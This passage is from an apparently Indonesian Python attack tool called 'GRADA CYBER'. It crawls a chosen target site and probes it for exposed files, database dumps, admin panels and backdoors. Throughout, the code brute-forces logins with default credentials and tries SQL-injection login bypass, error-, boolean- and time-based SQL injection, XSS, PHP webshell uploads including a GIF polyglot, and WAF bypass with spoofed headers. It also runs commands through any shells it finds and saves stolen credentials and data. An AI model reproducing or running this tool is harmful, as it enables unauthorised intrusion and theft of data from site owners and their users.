    ("administrator","administrator"),("administrator","password"),
    ("root","root"),("root","toor"),("user","user"),("test","test"),
]

PHP2SHELL_PAYLOADS = {
    "php_eval": "<?php eval($_POST['cmd']); ?>",
    "php_system": "<?php system($_GET['cmd']); ?>",
    "php_polyglot": "GIF89a<?php system($_GET['c']); ?>",
}

WAF_HEADERS = [
    {"X-Forwarded-For":"127.0.0.1"},{"X-Originating-IP":"127.0.0.1"},
    {"X-Remote-IP":"127.0.0.1"},{"X-Original-URL":"/admin"},
    {"X-Rewrite-URL":"/admin"},{"X-Custom-IP-Authorization":"127.0.0.1"},
]

def make_session():
    s = requests.Session()
    retry = Retry(total=2, backoff_factor=0.6,
                  status_forcelist=[429,500,502,503,504],
                  allowed_methods=["GET","HEAD"])
    a = HTTPAdapter(max_retries=retry, pool_connections=8, pool_maxsize=8)
    s.mount("http://", a); s.mount("https://", a)
    s.headers.update({"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                      "Accept-Language":"en-US,en;q=0.9,id;q=0.8","Connection":"keep-alive"})
    return s

sess = make_session()
base_u = urlparse(TARGET)
BASE = f"{base_u.scheme or 'https'}://{base_u.netloc}"
HOST = base_u.netloc
visited = set()
leaks = []; kw_hits = []; emails = set(); params = set()
forms = []; js_files = set()
reflections = []; sqli = []; nosqli = []; ldapi = []; rce = []; ssrf = []; xxe = []
admin_leaks = []; db_dumps = []; backdoors = []; shell_uploads = []
waf_bypass = []; bug_report = []; api_endpoints = []; auth_bypass = []
creds_found = []; unverified = []
site_up = False; waf_detected = None

LOCK = threading.Lock()
_current_delay = DELAY
_delay_lock = threading.Lock()
REQ_COUNT = 0
_req_lock = threading.Lock()

def req_inc():
    global REQ_COUNT
    with _req_lock:
        REQ_COUNT += 1

def budget_left():
    with _req_lock:
        return REQ_COUNT < BUDGET

def note_status(code):
    global _current_delay
    if code in (429, 503):
        with _delay_lock:
            _current_delay = min(_current_delay * 2, 3.0)
            log("BACKOFF", f"delay dinaikkan -> {_current_delay:.2f}s", C["Y"])

def write_locked(fh, text):
    with LOCK:
        fh.write(text); fh.flush()

f_leak = open(f"{OUTDIR}/leaks.txt","w",encoding="utf-8")
f_urls = open(f"{OUTDIR}/urls.txt","w",encoding="utf-8")
f_kw   = open(f"{OUTDIR}/keyword_hits.txt","w",encoding="utf-8")
f_ex   = open(f"{OUTDIR}/extras.txt","w",encoding="utf-8")
f_adm  = open(f"{OUTDIR}/admin_leaks.txt","w",encoding="utf-8")
f_db   = open(f"{OUTDIR}/database_dump.txt","w",encoding="utf-8")
f_exp  = open(f"{OUTDIR}/exploit_log.txt","w",encoding="utf-8")
f_ver  = open(f"{OUTDIR}/verified_data.txt","w",encoding="utf-8")
f_bd   = open(f"{OUTDIR}/backdoor_shell.txt","w",encoding="utf-8")
f_bug  = open(f"{OUTDIR}/bug_report.txt","w",encoding="utf-8")
f_waf  = open(f"{OUTDIR}/waf_bypass.txt","w",encoding="utf-8")
f_adv  = open(f"{OUTDIR}/advanced_injection.txt","w",encoding="utf-8")
f_cred = open(f"{OUTDIR}/creds_found.txt","w",encoding="utf-8")
f_api  = open(f"{OUTDIR}/api_endpoints.txt","w",encoding="utf-8")
f_auth = open(f"{OUTDIR}/auth_bypass.txt","w",encoding="utf-8")
f_unv  = open(f"{OUTDIR}/unverified.txt","w",encoding="utf-8")
f_val  = open(f"{OUTDIR}/validation_detail.txt","w",encoding="utf-8")
f_rep  = open(REPORT,"w",encoding="utf-8")

def rep(text): write_locked(f_rep, text)
def live(col, tag, msg):
    print(f"  {col}[{tag}]{C['X']} {msg}", flush=True)
    rep(f"[{tag}] {msg}\n")

def safe_get(url, **kw):
    if not budget_left():
        return None
    req_inc()
    sess.headers["User-Agent"] = random.choice(UAS)
    if _current_delay: time.sleep(_current_delay + random.uniform(0,0.15))
    kw.setdefault("timeout", TIMEOUT); kw.setdefault("allow_redirects", True)
    try:
        r = sess.get(url, **kw)
        note_status(r.status_code)
        return r
    except requests.RequestException:
        return None

def safe_post(url, data, **kw):
    if not budget_left():
        return None
    req_inc()
    sess.headers["User-Agent"] = random.choice(UAS)
    if _current_delay: time.sleep(_current_delay + random.uniform(0,0.15))
    kw.setdefault("timeout", TIMEOUT); kw.setdefault("allow_redirects", True)
    try:
        r = sess.post(url, data=data, **kw)
        note_status(r.status_code)
        return r
    except requests.RequestException:
        return None

def norm(u):
    p = urlparse(u); return f"{p.scheme}://{p.netloc.lower()}{p.path or '/'}"

def mark_unverified(kind, url, reason):
    unverified.append((kind, url, reason))
    write_locked(f_unv, f"UNVERIFIED-{kind}: {url} reason={reason}\n")
    log(f"{kind}-SUSPECT", f"[?] {url} reason={reason}", C["Y"])

# ================================================================
#  MULTI-STAGE VERIFIERS
# ================================================================

def verify_sqli_strong(url, method, inputs):
    """
    1) Baseline: kirim nilai normal 2x untuk lihat stabilitas.
    2) Kirim payload ' -> harus memicu error ATAU perubahan status/panjang konsisten.
    3) Kirim boolean TRUE vs FALSE (' AND 1=1-- -' vs ' AND 1=2-- -') -> respons harus BEDA.
    4) Time-based opsional: ' AND SLEEP(3)-- -' -> selisih waktu > 2.5s.
    Semua dicatat ke validation_detail.txt.
    """
    if not inputs: return False, ""
    u_key = inputs[0]
    # baseline stabil?
    b1 = safe_post(url, {u_key:"test"}) if method=="post" else safe_get(url, params={u_key:"test"})
    b2 = safe_post(url, {u_key:"test"}) if method=="post" else safe_get(url, params={u_key:"test"})
    if not b1 or not b2: return False, "no-baseline"
    stable = abs(len(b1.text) - len(b2.text)) < 50
    if not stable:
        return False, "baseline-unstable"

    # error-based
    r_err = safe_post(url, {u_key:"'"}) if method=="post" else safe_get(url, params={u_key:"'"})
    if r_err and any(e in r_err.text.lower() for e in SQLI_ERRORS):
        write_locked(f_val, f"[SQLI] {url} ERROR-BASED confirmed\n")
        return True, "error-based-confirmed"

    # boolean based
    t_pay = f"{u_key}=1' AND '1'='1"
    f_pay = f"{u_key}=1' AND '1'='2"
    r_true  = safe_post(url, {u_key:"1' AND '1'='1"}) if method=="post" else safe_get(url, params={u_key:"1' AND '1'='1"})
    r_false = safe_post(url, {u_key:"1' AND '1'='2"}) if method=="post" else safe_get(url, params={u_key:"1' AND '1'='2"})
    if r_true and r_false:
        len_t = len(r_true.text); len_f = len(r_false.text)
        if abs(len_t - len_f) > 100 and r_true.status_code == r_false.status_code:
            write_locked(f_val, f"[SQLI] {url} BOOLEAN-DIFF confirmed lenT={len_t} lenF={len_f}\n")
            return True, f"boolean-diff({len_t}vs{len_f})"
        else:
            write_locked(f_val, f"[SQLI] {url} boolean test no diff lenT={len_t} lenF={len_f}\n")

    # time-based
    t0 = time.time()
    r_sleep = safe_post(url, {u_key:"1' AND SLEEP(3)-- -"}) if method=="post" else safe_get(url, params={u_key:"1' AND SLEEP(3)-- -"})
    dt = time.time() - t0
    if r_sleep and dt > 2.5:
        write_locked(f_val, f"[SQLI] {url} TIME-BASED confirmed dt={dt:.2f}s\n")
        return True, f"time-based({dt:.1f}s)"

    return False, "no-proof"


def verify_xss_real(url, method, inputs, payload):
    """
    Bukti XSS:
    - payload harus utuh (tanpa encoding) di respons
    - berada di dalam context executable: <script>...</script> atau event handler on*=
    - dilakukan 2x dengan token beda untuk memastikan bukan static text.
    """
    if not inputs: return False, ""
    token1 = f"grada{random.randint(1000,9999)}xss"
    token2 = f"grada{random.randint(1000,9999)}xss"
    results = []
    for tok in (token1, token2):
        p = f"<script>var {tok}=1</script><img src=x onerror=alert('{tok}')>"
        data = {i: p for i in inputs[:3]}
        r = safe_post(url, data) if method=="post" else safe_get(url, params=data)
        if not r:
            return False, "no-response"
        body = r.text
        if tok not in body:
            return False, f"token-{tok}-missing"
        # harus di context script atau atribut event
        ctx_script = re.search(r"<script[^>]*>[^<]*"+re.escape(tok), body, re.S|re.I)
        ctx_attr   = re.search(r"onerror\s*=\s*['\"][^'\"]*"+re.escape(tok), body, re.I)
        if ctx_script or ctx_attr:
            results.append(tok)
        else:
            return False, f"token-{tok}-not-executable-context"
    if len(results) == 2:
        write_locked(f_val, f"[XSS] {url} DOUBLE-TOKEN CONFIRMED ({token1},{token2})\n")
        return True, f"double-token-confirmed"
    return False, "single-only"


def verify_login_success(url, method, usr_field, pwd_field, creds):
    """
    Bukti login berhasil:
    - Kirim kredensial -> harus 302/301/200 dengan session cookie baru
    - Follow redirect -> halaman akhir harus punya indikator 'logged-in' (logout/sign out/profil/dashboard)
    - Tidak boleh kembali ke form login (ada <input type=password>)
    - Dilakukan 2x: pakai creds valid vs invalid. Kalau respons sama -> bukan bukti.
    """
    u, p = creds
    # test invalid dulu
    d_bad = {usr_field: "invalid_user_zzz", pwd_field: "invalid_pass_zzz"}
    d_good = {usr_field: u, pwd_field: p}
    r_bad = safe_post(url, d_bad) if method=="post" else safe_get(url, params=d_bad)
    r_good = safe_post(url, d_good) if method=="post" else safe_get(url, params=d_good)
    if not r_bad or not r_good: return False, "no-response"

    # harus ada perbedaan perilaku antara invalid dan valid
    same_status = r_bad.status_code == r_good.status_code
    same_len = abs(len(r_bad.text) - len(r_good.text)) < 100
    if same_status and same_len:
        return False, "same-behavior-valid-vs-invalid"

    # cek cookie baru
    bad_cookies = set(r_bad.cookies.keys())
    good_cookies = set(r_good.cookies.keys())
    new_cookies = good_cookies - bad_cookies

    # cek halaman setelah redirect
    body_good = r_good.text.lower()
    if '<input type="password"' in body_good and ('login' in body_good or 'sign in' in body_good):
        return False, "still-on-login-page"

    logged_markers = ["logout","log out","sign out","keluar","profile","dashboard","admin"]
    has_marker = any(m in body_good for m in logged_markers)
    if not has_marker:
        return False, "no-logged-in-marker"

    if new_cookies or not same_status or not same_len:
        write_locked(f_val, f"[LOGIN] {url} CONFIRMED user={u} new_cookies={list(new_cookies)} status_good={r_good.status_code} status_bad={r_bad.status_code}\n")
        return True, f"new_cookie={bool(new_cookies)} status_diff={not same_status}"

    return False, "no-proof"


def verify_waf_bypass(url, blocked_status, blocked_body, bypass_resp):
    """
    Bukti bypass WAF: respons bypass harus benar-benar berisi data yang sebelumnya terblokir,
    bukan cuma status 200 tapi halaman error/captcha.
    """
    if not bypass_resp or bypass_resp.status_code not in (200,206):
        return False, "status-not-200"
    body = bypass_resp.text
    # kalau body sama persis dengan blocked body -> bukan bypass
    if len(body) == len(blocked_body) and body == blocked_body:
        return False, "same-body"
    # harus bukan halaman error umum
    err_markers = ["access denied","403 forbidden","blocked","cloudflare","captcha","attention required"]
    if any(m in body.lower() for m in err_markers):
        return False, "error-page"
    # harus ada konten nyata (bukan halaman kosong)
    if len(body) < 200:
        return False, "too-small"
    write_locked(f_val, f"[WAF] {url} BYPASS CONFIRMED status_bypass={bypass_resp.status_code} len={len(body)}\n")
    return True, f"real-content({len(body)}b)"


def verify_backdoor_real(url, r):
    """
    Bukti backdoor:
    - respons awal harus 200 & body bukan HTML biasa (Content-Type bukan text/html) atau minimal body berisi kode php
    - harus ada php tag + fungsi eksekusi
    - PROOF: kirim token random 2x, harus muncul di respons 2x
    - tidak boleh sekadar mencetak token statis; token harus sama persis dengan yang kita kirim.
    """
    if not r or r.status_code != 200: return False, "status"
    body = r.text[:20000]
    if "<?php" not in body.lower(): return False, "no-php-tag"
    if not any(d in body.lower() for d in ["eval(","system(","shell_exec(","passthru(","exec("]):
        return False, "no-dangerous-fn"
    proofs = []
    for _ in range(2):
        token = "GRADA_PROOF_" + str(random.randint(10000,99999))
        p = safe_get(url, params={"cmd":f"echo {token}","c":f"echo {token}","x":f"echo {token}"})
        if p and token in p.text:
            proofs.append(token)
        else:
            return False, "no-exec-proof"
    if len(proofs) == 2:
        write_locked(f_val, f"[BACKDOOR] {url} EXEC-PROOF 2x tokens={proofs}\n")
        return True, f"exec-proof 2x"
    return False, "only-1-proof"


def verify_shell_upload_real(url, inp):
    """
    Bukti shell upload: upload payload -> follow redirect -> fetch file -> eksekusi token 2x beda.
    """
    if not inp: return False, ""
    tokens = []
    for _ in range(2):
        token = "GRADA_UPLOAD_" + str(random.randint(10000,99999))
        payload = f"<?php echo '{token}'; ?>"
        data = {i: payload for i in inp[:3]}
        r = safe_post(url, data)
        if not r: return False, "no-response"
        if token not in r.text:
            # mungkin file tersimpan dan bisa diakses via url lain? cek beberapa
            candidates = re.findall(r'href=["\']([^"\']+\.php)["\']', r.text)
            found = False
            for c in candidates[:3]:
                full = urljoin(url, c)
                p = safe_get(full)
                if p and token in p.text:
                    found = True
                    break
            if not found:
                return False, f"token-not-found-{token}"
        tokens.append(token)
    if len(tokens) == 2:
        write_locked(f_val, f"[SHELL] {url} DOUBLE-TOKEN CONFIRMED {tokens}\n")
        return True, "double-token-confirmed"
    return False, "single-token-only"


def verify_api_security(url, r):
    """
    Bukti API rentan:
    - 401/403 tanpa auth -> aman (skip)
    - 200 tanpa auth TAPI response mengandung data sensitif (user, token, key, email, password) -> bocor
    - 200 tanpa auth TAPI response hanya 'ok' -> tidak masuk laporan utama
    """
    if not r or r.status_code not in (200,206):
        return False, f"status-{r.status_code if r else 'none'}"
    body = r.text[:30000]
    if len(body) < 50:
        return False, "too-small"
    sensitive_markers = ["email","password","token","secret","api_key","user_id","session","access_token"]
    found = [m for m in sensitive_markers if m in body.lower()]
    if len(found) < 2:
        return False, f"no-sensitive-data"
    # valid JSON?
    is_json = False
    try:
        json.loads(body); is_json = True
    except Exception:
        if body.strip().startswith("{") or body.strip().startswith("["):
            is_json = True
    if not is_json:
        return False, "not-json"
    write_locked(f_val, f"[API] {url} SENSITIVE-RESPONSE confirmed markers={found[:3]} len={len(body)}\n")
    return True, f"sensitive-json markers={found[:2]}"


# ================================================================
#  DETECT WAF
# ================================================================
def detect_waf(r):
    global waf_detected
    if not r: return None
    h = {k.lower():v for k,v in r.headers.items()}
    srv = h.get("server","").lower()
    if "cloudflare" in srv or "cf-ray" in h: waf_detected = "Cloudflare"
    elif "akamai" in srv: waf_detected = "Akamai"
    elif "aws" in srv or "x-amz" in h: waf_detected = "AWS WAF"
    elif "sucuri" in srv: waf_detected = "Sucuri"
    elif "imperva" in srv or "incap" in srv: waf_detected = "Imperva"
    elif "mod_security" in srv or "modsecurity" in srv: waf_detected = "ModSecurity"
    return waf_detected

rep(f"# GRADA CYBER REPORT (PC EDITION)\n")
rep(f"# Target : {TARGET}\n")
rep(f"# Time   : {datetime.now()}\n")
rep(f"# Status : 80% DEVELOPMENT\n")

log("PING", f"cek target {BASE}...", C["C"])
r0 = safe_get(TARGET)
if r0 and r0.status_code < 500:
    site_up = True
    waf = detect_waf(r0)
    log("STATUS", f"[✓] {BASE} ONLINE (HTTP {r0.status_code})", C["G"])
    rep(f"# Online : HTTP {r0.status_code}\n\n")
    if waf:
        log("WAF", f"[!] terdeteksi: {waf}", C["Y"])
        rep(f"[WAF] {waf}\n")
else:
    site_up = False
    log("STATUS", f"[X] {BASE} TIDAK BISA DIKUNJUNGI", C["R"])
    rep(f"# Online : OFFLINE\n\n")

# ================================================================
#  PROBE SENSITIVE + VERIFY
# ================================================================
def probe_one(path):
    url = BASE.rstrip("/") + path
    r = safe_get(url, allow_redirects=False)
    if not r: return
    if r.status_code not in (200,206):
        if r.status_code == 403 and site_up:
            for hd in WAF_HEADERS:
                r2 = safe_get(url, headers=hd, allow_redirects=False)
                if r2 and r2.status_code in (200,206):
                    ok, reason = verify_waf_bypass(url, r.status_code, r.text, r2)
                    if ok:
                        waf_bypass.append((url, hd, reason))
                        write_locked(f_waf, f"WAF BYPASS VERIFIED: {url} -> {hd} ({reason})\n")
                        log("WAF-BYPASS", f"[✓] {url} -> {hd} ({reason})", C["G"])
                        leaks.append(url)
                        write_locked(f_leak, f"\n===== {url} (bypass) =====\n{r2.text[:30000]}\n")
                        live(C["G"], "WAF-BYPASS", f"{url} -> {hd}")
                    else:
                        mark_unverified("WAF", url, reason)
                    break
        return
    body = r.text[:30000]
    sig = SIGS.get(path)
    if sig and not any(s.lower() in body.lower() for s in sig):
        return
    if url in leaks: return
    leaks.append(url)
    write_locked(f_leak, f"\n===== {url} ({r.status_code}, {len(r.content)}b) =====\n{r.text[:30000]}\n")
    log("FOUND", f"[✓] {url}  ({len(r.content)}b)", C["G"])
    live(C["G"], "LEAK", f"{url} ({len(r.content)}b)")

    # API endpoints
    if any(x in path for x in ["/api/","swagger","openapi","graphql"]):
        ok, reason = verify_api_security(url, r)
        if ok:
            api_endpoints.append((url, reason))
            write_locked(f_api, f"API VERIFIED: {url} ({reason})\n")
            live(C["B"], "API", f"{url} ({reason})")
        else:
            mark_unverified("API", url, reason)

    # DB
    if path.endswith((".sql",".sql.gz",".sqlite",".db")) or "database" in path:
        score = 0; reasons = []
        tables = re.findall(r"CREATE TABLE\s+`?(\w+)`?", body, re.I)
        inserts = re.findall(r"INSERT INTO\s+`?(\w+)`?", body, re.I)
        if tables: score += 2; reasons.append(f"tables={len(tables)}")
        if inserts: score += 2; reasons.append(f"inserts={len(inserts)}")
        if len(tables) >= 2 and len(inserts) >= 1: score += 2; reasons.append("multi-table")
        if re.search(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", body): score += 1; reasons.append("email")
        if re.search(r"password|passwd", body, re.I): score += 1; reasons.append("password-field")
        if len(body) > 500: score += 1; reasons.append("size>500")
        if score >= 5:
            db_dumps.append((url, len(r.content), score, reasons))
            write_locked(f_db, f"\n===== DB DUMP VERIFIED: {url} score={score} {reasons} =====\n{body[:50000]}\n")
            live(C["G"], "DB", f"{url} score={score}")
        else:
            mark_unverified("DB", url, f"score={score}")

    # ADMIN
    if any(x in path for x in ["/admin","/dashboard","/panel","/cpanel","/wp-admin","/administrator"]):
        t = r.text.lower()
        has_pass = '<input' in t and 'type="password"' in t
        markers = ["logout","log out","sign out","keluar","admin panel","panel admin",
                   "manage user","upload berita","upload news","tambah berita",
                   "dashboard admin","admin dashboard","user management","manajemen user"]
        found = [m for m in markers if m in t]
        has_nav = bool(re.search(r'href=["\'][^"\']*(admin|dashboard|panel|manage)[^"\']*["\']', t))
        if len(t) > 800 and not has_pass and len(found) >= 2 and has_nav:
            admin_leaks.append((url, r.status_code, len(r.content), found[:2]))
            write_locked(f_adm, f"ADMIN VERIFIED: {url} markers={found[:2]}\n")
            live(C["M"], "ADMIN", f"{url} markers={found[:2]}")
        else:
            reason = f"markers={len(found)} pass_form={has_pass} nav={has_nav}"
            mark_unverified("ADMIN", url, reason)

    # BACKDOOR
    if any(x in path for x in ["/shell","/cmd","/eval","/backdoor","/upload.php"]):
        ok, reason = verify_backdoor_real(url, r)
        if ok:
            backdoors.append((url, reason))
            write_locked(f_bd, f"BACKDOOR VERIFIED: {url} {reason}\n")
            live(C["R"], "BACKDOOR", f"{url} ({reason})")
        else:
            mark_unverified("BACKDOOR", url, reason)

def probe_all():
    if not site_up:
        log("PROBE", "skip probe (offline)", C["R"])
        return
    log("PROBE", f"{len(PATHS)} path -> {BASE} (budget={BUDGET})", C["Y"])
    for p in PATHS:
        if not budget_left():
            log("BUDGET", "habis, stop probe", C["Y"])
            break
        probe_one(p)

# ================================================================
#  ACTIVE TESTS PER FORM
# ================================================================
def test_form(f):
    a = f["action"]; m = f["method"]; inp = f["inputs"]
    if not inp: return

    # XSS strong
    ok, reason = verify_xss_real(a, m, inp, "")
    if ok:
        reflections.append((a, reason))
        write_locked(f_exp, f"XSS VERIFIED: {a} ({reason})\n")
        write_locked(f_bug, f"BUG XSS: {a}\n")
        live(C["M"], "XSS", f"{a} ({reason})")
    else:
        mark_unverified("XSS", a, reason)

    # SQLi strong
    ok, reason = verify_sqli_strong(a, m, inp)
    if ok:
        sqli.append((a, reason))
        write_locked(f_exp, f"SQLI VERIFIED: {a} ({reason})\n")
        write_locked(f_bug, f"BUG SQLI: {a}\n")
        live(C["R"], "SQLI", f"{a} ({reason})")
    else:
        mark_unverified("SQLI", a, reason)

    # login brute & validation
    usr = next((i for i in inp if any(x in i.lower() for x in ["user","name","login","email"])), None)
    pwd = next((i for i in inp if any(x in i.lower() for x in ["pass","pwd"])), None)
    if usr and pwd:
        for u,p in CREDS[:8]:
            ok, reason = verify_login_success(a, m, usr, pwd, (u,p))
            if ok:
                creds_found.append((a, u, p, reason))
                write_locked(f_cred, f"{a} | {u}:{p} | {reason}\n")
                write_locked(f_exp, f"CRED VERIFIED: {a} -> {u}:{p} ({reason})\n")
                live(C["G"], "CRED", f"{a} | {u}:{p}")
                break

    # auth bypass sql
    if usr and pwd:
        for u,p in SQLI_AUTH_BYPASS:
            ok, reason = verify_login_success(a, m, usr, pwd, (u,p))
            if ok:
                auth_bypass.append((a, u, p, reason))
                write_locked(f_auth, f"AUTH BYPASS VERIFIED: {a} -> {u}:{p} ({reason})\n")
                live(C["G"], "AUTH-BYPASS", f"{a} | {u}:{p}")
                break

    # shell upload strong
    ok, reason = verify_shell_upload_real(a, inp)
    if ok:
        shell_uploads.append((a, reason))
        write_locked(f_bd, f"SHELL UPLOAD VERIFIED: {a} ({reason})\n")
        live(C["R"], "SHELL", f"{a} ({reason})")
    else:
        if reason and reason != "no-response":
            mark_unverified("SHELL", a, reason)

# ================================================================
#  CRAWLER
# ================================================================
def kw_scan(url, text):
    low = text.lower()
    for k in KEYWORDS:
        if k in low:
            kw_hits.append((url, k))
            write_locked(f_kw, f"{url} -> {k}\n")
            log("KW", f"'{k}' @ {url}", C["G"])
            return

def extract(url, soup, text):
    links = []
    for a in soup.find_all("a", href=True):
        nxt = urljoin(url, a["href"]).split("#")[0]
        if nxt.startswith("http") and urlparse(nxt).netloc == HOST:
            links.append(nxt)
    for f in soup.find_all("form"):
        action = urljoin(url, f.get("action") or url)
        method = (f.get("method") or "get").lower()
        inputs = [i.get("name") for i in f.find_all(["input","textarea"]) if i.get("name")]
        forms.append({"action":action,"method":method,"inputs":inputs})
        for i in inputs: params.add(i)
    for k in parse_qs(urlparse(url).query): params.add(k)
    for s in soup.find_all("script", src=True): js_files.add(urljoin(url, s["src"]))
    for m in re.findall(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", text):
        emails.add(m.lower())
    return links

def bug_scan(url, r):
    issues = []
    if "X-Powered-By" in r.headers: issues.append(f"X-Powered-By={r.headers['X-Powered-By']}")
    if "directory listing" in r.text.lower(): issues.append("directory-listing")
    if "phpinfo()" in r.text.lower(): issues.append("phpinfo-exposed")
    if "index of /" in r.text.lower(): issues.append("index-of")
    if "set-cookie" in r.headers and "httponly" not in r.headers.get("set-cookie","").lower():
        issues.append("cookie-no-httponly")
    if "content-security-policy" not in {k.lower() for k in r.headers}:
        issues.append("missing-csp")
    for i in issues:
        bug_report.append((url, i))
        write_locked(f_bug, f"{url} -> {i}\n")

# ================================================================
#  RUN
# ================================================================
probe_all()

if site_up:
    queue = [(TARGET, 0)]
    log("CRAWL", f"mulai crawl sequential dari {TARGET} (delay={DELAY}s, budget={BUDGET})", C["C"])
    while queue and budget_left():
        url, depth = queue.pop(0)
        n = norm(url)
        if n in visited: continue
        visited.add(n)
        r = safe_get(url)
        if not r or r.status_code != 200: continue
        ct = r.headers.get("Content-Type","")
        if "text/html" not in ct: continue
        write_locked(f_urls, f"{url}\n")
        log("URL", f"[✓] {url} ({len(r.content)}b) req={REQ_COUNT}/{BUDGET}", C["G"])
        soup = BeautifulSoup(r.text, "html.parser")
        kw_scan(url, r.text)
        bug_scan(url, r)
        links = extract(url, soup, r.text)
        for f in forms[-3:]:
            if not budget_left(): break
            test_form(f)
        if depth < MAX_DEPTH:
            for l in links:
                if norm(l) not in visited:
                    queue.append((l, depth+1))
    if not budget_left():
        log("BUDGET", f"budget {BUDGET} tercapai, crawl dihentikan", C["Y"])
else:
    log("CRAWL", "skip crawl (offline)", C["R"])

# save extras
with f_ex as f:
    f.write(f"# GRADA CYBER report {datetime.now()}\n")
    f.write(f"# target: {TARGET}\n# site_up: {site_up}\n# waf: {waf_detected}\n\n[emails]\n")
    for e in sorted(emails): f.write(f"{e}\n")
    f.write("\n[params]\n")
    for p in sorted(params): f.write(f"{p}\n")
    f.write("\n[forms]\n")
    for fm in forms: f.write(f"{fm['method'].upper()} {fm['action']} -> {fm['inputs']}\n")
    f.write("\n[js]\n")
    for j in sorted(js_files): f.write(f"{j}\n")

# verified_data
with open(f"{OUTDIR}/verified_data.txt","w",encoding="utf-8") as fv:
    fv.write(f"# VERIFIED DATA - {TARGET}\n# time: {datetime.now()}\n\n")
    if db_dumps:
        fv.write("[DB VERIFIED]\n")
        for u,sz,sc,rs in db_dumps: fv.write(f"{u} size={sz} score={sc} reasons={rs}\n")
    if admin_leaks:
        fv.write("\n[ADMIN VERIFIED]\n")
        for u,sc,ln,mk in admin_leaks: fv.write(f"{u} [{sc}] {ln}b markers={mk}\n")
    if creds_found:
        fv.write("\n[CREDENTIALS VERIFIED]\n")
        for a,u,p,reason in creds_found: fv.write(f"{a} | {u}:{p} | {reason}\n")
    if auth_bypass:
        fv.write("\n[AUTH BYPASS VERIFIED]\n")
        for a,u,p,reason in auth_bypass: fv.write(f"{a} | {u}:{p} | {reason}\n")
    if backdoors:
        fv.write("\n[BACKDOORS VERIFIED]\n")
        for u,reason in backdoors: fv.write(f"{u} ({reason})\n")
    if shell_uploads:
        fv.write("\n[SHELL UPLOAD VERIFIED]\n")
        for u,reason in shell_uploads: fv.write(f"{u} ({reason})\n")
    if sqli:
        fv.write("\n[SQLI VERIFIED]\n")
        for u,reason in sqli: fv.write(f"{u} ({reason})\n")
    if reflections:
        fv.write("\n[XSS VERIFIED]\n")
        for u,reason in reflections: fv.write(f"{u} ({reason})\n")
    if api_endpoints:
        fv.write("\n[API VERIFIED]\n")
        for u,reason in api_endpoints: fv.write(f"{u} ({reason})\n")

# grada_cyber
rep("\n\n" + "="*60 + "\n")
rep("             GRADA CYBER - LAPORAN LENGKAP (PC)\n")
rep("="*60 + "\n")
rep(f"Target : {TARGET}\n")
rep(f"Status : {'ONLINE' if site_up else 'OFFLINE'}\n")
rep(f"WAF    : {waf_detected or 'none'}\n")
rep(f"Pages  : {len(visited)}\n")
rep(f"Budget : {REQ_COUNT}/{BUDGET} requests\n")
rep(f"Mode   : Sequential (workers={WORKERS}, delay={_current_delay:.2f}s)\n")
rep(f"Time   : {datetime.now()}\n\n")

rep("[1] CREDENTIAL VERIFIED\n")
if creds_found:
    for a,u,p,r in creds_found: rep(f"  LOGIN : {a}\n  USER  : {u}\n  PASS  : {p}\n  PROOF : {r}\n  ---\n")
else: rep("  (tidak ada)\n")

rep("\n[2] AUTH BYPASS VERIFIED\n")
if auth_bypass:
    for a,u,p,r in auth_bypass: rep(f"  {a} | {u}:{p} ({r})\n")
else: rep("  (tidak ada)\n")

rep("\n[3] ADMIN DASHBOARD VERIFIED\n")
if admin_leaks:
    for u,sc,ln,mk in admin_leaks: rep(f"  {u} [{sc}] {ln}b markers={mk}\n")
else: rep("  (tidak ada)\n")

rep("\n[4] DATABASE DUMP VERIFIED\n")
if db_dumps:
    for u,sz,sc,rs in db_dumps: rep(f"  {u} size={sz} score={sc} {rs}\n")
else: rep("  (tidak ada)\n")

rep("\n[5] BACKDOOR VERIFIED\n")
if backdoors:
    for u,reason in backdoors: rep(f"  {u} ({reason})\n")
else: rep("  (tidak ada)\n")

rep("\n[6] SHELL UPLOAD VERIFIED\n")
if shell_uploads:
    for u,reason in shell_uploads: rep(f"  {u} ({reason})\n")
else: rep("  (tidak ada)\n")

rep("\n[7] SQLI VERIFIED\n")
if sqli:
    for u,reason in sqli: rep(f"  SQLI : {u} ({reason})\n")
else: rep("  (tidak ada)\n")

rep("\n[8] XSS VERIFIED\n")
if reflections:
    for u,reason in reflections: rep(f"  XSS  : {u} ({reason})\n")
else: rep("  (tidak ada)\n")

rep("\n[9] API VERIFIED\n")
if api_endpoints:
    for u,reason in api_endpoints: rep(f"  {u} ({reason})\n")
else: rep("  (tidak ada)\n")

rep("\n[10] WAF BYPASS\n")
if waf_bypass:
    for u,hd,reason in waf_bypass: rep(f"  {u} -> {hd} ({reason})\n")
else: rep("  (tidak ada)\n")

rep("\n[11] BUG / CELAH\n")
if bug_report:
    for u,i in bug_report: rep(f"  {u} -> {i}\n")
else: rep("  (tidak ada)\n")

rep("\n[12] LEAKS / FILE SENSITIF (signature-verified)\n")
if leaks:
    for u in leaks: rep(f"  {u}\n")
else: rep("  (tidak ada)\n")

rep("\n[13] UNVERIFIED (gagal validasi)\n")
with open(f"{OUTDIR}/unverified.txt") as fu:
    c = fu.read()
    rep(c if c.strip() else "  (tidak ada)\n")

print()
print(f"{C['M']}  ============== GRADA CYBER SUMMARY =============={C['X']}")
print(f"  target   : {TARGET}  ({'ONLINE' if site_up else 'OFFLINE/TIMEOUT'})")
print(f"  waf      : {waf_detected or 'none'}")
print(f"  mode     : sequential (workers={WORKERS}, delay={_current_delay:.2f}s)")
print(f"  budget   : {REQ_COUNT}/{BUDGET} requests")
print(f"  pages    : {len(visited)}")
print(f"  leaks    : {len(leaks)}")
print(f"  api      : {len(api_endpoints)} (verified)")
print(f"  admin    : {len(admin_leaks)} (verified)")
print(f"  database : {len(db_dumps)} (verified)")
print(f"  creds    : {len(creds_found)} (verified)")
print(f"  authbp   : {len(auth_bypass)} (verified)")
print(f"  sqli     : {len(sqli)} (verified)")
print(f"  xss      : {len(reflections)} (verified)")
print(f"  shell    : {len(shell_uploads)} (verified)")
print(f"  backdoor : {len(backdoors)} (verified)")
print(f"  bugs     : {len(bug_report)}")
print(f"  unverified: {len(unverified)}")
print(f"{C['M']}  ================================================{C['X']}")
print(f"\n  {C['G']}LAPORAN LENGKAP : ./{REPORT}{C['X']}")
print(f"  {C['Y']}UNVERIFIED      : ./{OUTDIR}/unverified.txt{C['X']}")
